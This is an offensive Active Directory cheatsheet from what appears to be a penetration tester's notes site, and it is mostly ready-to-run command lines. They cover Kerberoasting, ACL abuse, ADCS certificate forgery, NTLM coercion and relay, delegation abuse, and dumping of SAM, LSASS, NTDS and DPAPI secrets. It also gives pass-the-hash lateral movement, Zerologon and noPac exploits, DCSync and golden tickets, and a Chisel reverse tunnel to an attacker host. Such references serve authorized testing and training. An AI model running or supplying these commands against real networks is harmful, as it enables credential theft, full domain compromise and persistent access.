---
title: "AD Attack Primitives Cheatsheet"
description: "Quick reference for the Kerberos, ACL, and ADCS techniques I reach for most, with the one-liners."
category_label: "Cheatsheet"
---

A condensed reference for the Active Directory primitives that show up again and
again. Commands assume NetExec (`nxc`), Impacket, Certipy, and bloodyAD. Techniques
only: run them only against systems you're authorized to test. For the lifecycle view
of how these fit together, see the
[AD Attack Map]({{ '/notes/ad-attack-map/' | relative_url }}).

## Kerberos roasting

| Technique | Needs | One-liner |
|---|---|---|
| AS-REP roast | user without pre-auth | `nxc ldap <dc> -u <u> -p <p> --asreproast .` |
| Kerberoast | any domain user | `nxc ldap <dc> -u <u> -p <p> --kerberoasting .` |
| Targeted Kerberoast | `GenericWrite` over target | `targetedKerberoast.py -d <dom> -u <u> -p <p> --use-ldaps` |
| Timeroast | unauth, NTP (123/UDP) | `nxc smb <dc> -u '' -p '' -M timeroast` |

Crack TGS/AS-REP with John or hashcat (`-m 31300` for timeroast hashes). If a hash
is AES-256 (`etype 18`) it likely won't crack: pivot to Shadow Credentials.

## ACL abuse (BloodHound → action)

- **ForceChangePassword** → `net rpc password "<target>" "<new>" -U "<dom>"/"<you>"%"<pass>" -S "<dom>"`
- **AddSelf / group write** → `net rpc group addmem "<group>" "<you>" -U "<dom>"/"<you>"%<pass> -S "<dom>"`
- **GenericWrite over user** → targeted Kerberoast, or Shadow Credentials.
- **userAccountControl: WRITE** → add `DONT_REQ_PREAUTH` (AS-REP) or clear `ACCOUNTDISABLE` with bloodyAD.
- **logonHours: WRITE** → `bloodyAD ... set object <u> logonHours -v '////...' --b64` to lift time restrictions.
- **WriteDacl on domain root** → grant DCSync: `impacket-dacledit -action write -rights DCSync -principal <you> -target-dn 'DC=dom,DC=local' <dom>/<you>:<pass>`

## Shadow Credentials

With write access (`GenericWrite`/`GenericAll`/`AddKeyCredentialLink`) over a target,
inject a key into `msDS-KeyCredentialLink` and authenticate via PKINIT:

```bash
certipy-ad shadow auto -u <you>@<dom> -p <pass> -account <target> -dc-ip <dc>
```

Quieter than a password reset, survives password changes, and sidesteps uncrackable hashes.

## AD CS (ESC1)

```bash
certipy-ad find -u <u> -p <p> -dc-ip <dc> -target <dc-fqdn> -vulnerable
certipy-ad req  -u <u> -p <p> -dc-ip <dc> -target <dc-fqdn> -ca <CA> -template <tmpl> \
  -upn administrator@<dom> -ns <dc> -ldap-port 389 -sid <admin-SID>
certipy-ad auth -pfx administrator.pfx -dc-ip <dc>
```

- Use `-ldap-port 389` when RPC times out (dynamic high ports blocked).
- Add `-sid` to beat the "Object SID mismatch" from modern DC patches.
- For ESC2 through ESC10 and the relay-based ESC8, see the ADCS lane in the [AD Attack Map]({{ '/notes/ad-attack-map/' | relative_url }}).

## gMSA

```bash
nxc ldap <dc-fqdn> -u <u> -p <p> --gmsa      # with ReadGMSAPassword over the account
```

## SeBackupPrivilege → local SAM

```bash
reg save HKLM\SAM sam.save & reg save HKLM\SYSTEM system.save
impacket-secretsdump -sam sam.save -system system.save LOCAL
```

Works even when `whoami /priv` shows the privilege as *Disabled*.

## NTLM relay & coercion

Coerce a machine account to authenticate, then relay it somewhere useful.

```bash
# coerce (pick one)
PetitPotam.py -d <dom> -u <u> -p <p> <listener> <target>
printerbug.py '<dom>/<u>:<p>'@<target> <listener>
coercer.py -u <u> -d <dom> -p <p> -t <target> -l <listener>

# relay targets
nxc smb <range> --gen-relay-list relay.txt                  # find unsigned SMB first
ntlmrelayx.py -tf relay.txt -smb2support -socks             # SMB (unsigned hosts)
ntlmrelayx.py -t ldaps://<dc> --remove-mic --delegate-access --add-computer   # RBCD
ntlmrelayx.py -t ldap://<dc> --shadow-credentials --shadow-target '<dc>'      # shadow creds
ntlmrelayx.py -t http://<dc>/certsrv/certfnsh.asp --adcs --template DomainController  # ESC8
ntlmrelayx.py -t dcsync://<dc2> -smb2support                # relay DC auth straight to DCSync
```

## Kerberos delegation

```bash
# unconstrained: coerce a DC, grab its TGT from memory
Rubeus.exe monitor /interval:5            # or: sekurlsa::tickets /export

# constrained (msDS-AllowedToDelegateTo): S4U
getST.py -spn <spn> -impersonate administrator -hashes :<hash> '<dom>/<svc_account>'

# RBCD: add a computer I control, set it as the delegate, then S4U
addcomputer.py -computer-name 'EVIL$' -computer-pass '<p>' '<dom>/<u>:<p>'
rbcd.py -delegate-from 'EVIL$' -delegate-to '<target>$' -action write -hashes :<hash> '<dom>/<u>'
getST.py -self -impersonate administrator -dc-ip <dc> '<dom>/EVIL$:<p>'
```

## Credential dumping (local admin on a host)

```bash
nxc smb <ip> -u <u> -p <p> --sam        # local SAM hashes
nxc smb <ip> -u <u> -p <p> --lsa        # LSA secrets (service / machine creds)
nxc smb <ip> -u <u> -p <p> -M lsassy    # LSASS: plaintext, NT hashes, TGTs
nxc smb <dc> -u <u> -p <p> --ntds       # full NTDS.dit on a DC
DonPAPI <dom>/<u>:<p>@<ip>              # DPAPI: browser & credential-vault secrets
```

Offline from saved hives: `secretsdump.py -sam SAM -system SYSTEM LOCAL`.

## Lateral movement by secret

| I hold | One-liner |
|---|---|
| password | `psexec.py <dom>/<u>:<p>@<ip>` or `evil-winrm -i <ip> -u <u> -p <p>` |
| NT hash (PTH) | `wmiexec.py -hashes :<hash> <u>@<ip>` or `evil-winrm -i <ip> -u <u> -H <hash>` |
| NT hash / AES (PTK) | `getTGT.py -hashes :<hash> <dom>/<u>`, then Impacket with `-k -no-pass` |
| ticket (PTT) | `export KRB5CCNAME=t.ccache; psexec.py -k -no-pass <dom>/<u>@<fqdn>` |
| cert (PTCert) | `certipy auth -pfx <c>.pfx -dc-ip <dc>` for an NT hash / TGT |

## Quick-win CVEs

```bash
nxc smb <dc> -M zerologon             # CVE-2020-1472 (exploit via the safe relay path)
nxc smb <dc> -u <u> -p <p> -M nopac   # CVE-2021-42278/42287 -> DCSync
findstr /S /I cpassword \\<fqdn>\sysvol\*.xml   # GPP MS14-025
# also: PrintNightmare (CVE-2021-1675/34527), Certifried (CVE-2022-26923, certipy account create)
```

## DCSync & persistence

```bash
secretsdump.py '<dom>/<u>:<p>'@<dc>                 # DCSync everything
mimikatz "lsadump::dcsync /user:<dom>\krbtgt"      # just krbtgt
ticketer.py -aesKey <krbtgt_aes> -domain-sid <sid> -domain <dom> anyuser   # golden ticket
```

See the [DCSync]({{ '/notes/dcsync/' | relative_url }}),
[Golden Ticket]({{ '/notes/golden-ticket/' | relative_url }}) and
[Silver Ticket]({{ '/notes/silver-ticket/' | relative_url }}) notes for the full workflow.

## Pivoting (Chisel)

```bash
# attacker
chisel server -p 8000 --reverse
# victim
./chisel.exe client <attacker-ip>:8000 R:<port>:127.0.0.1:<port>
```
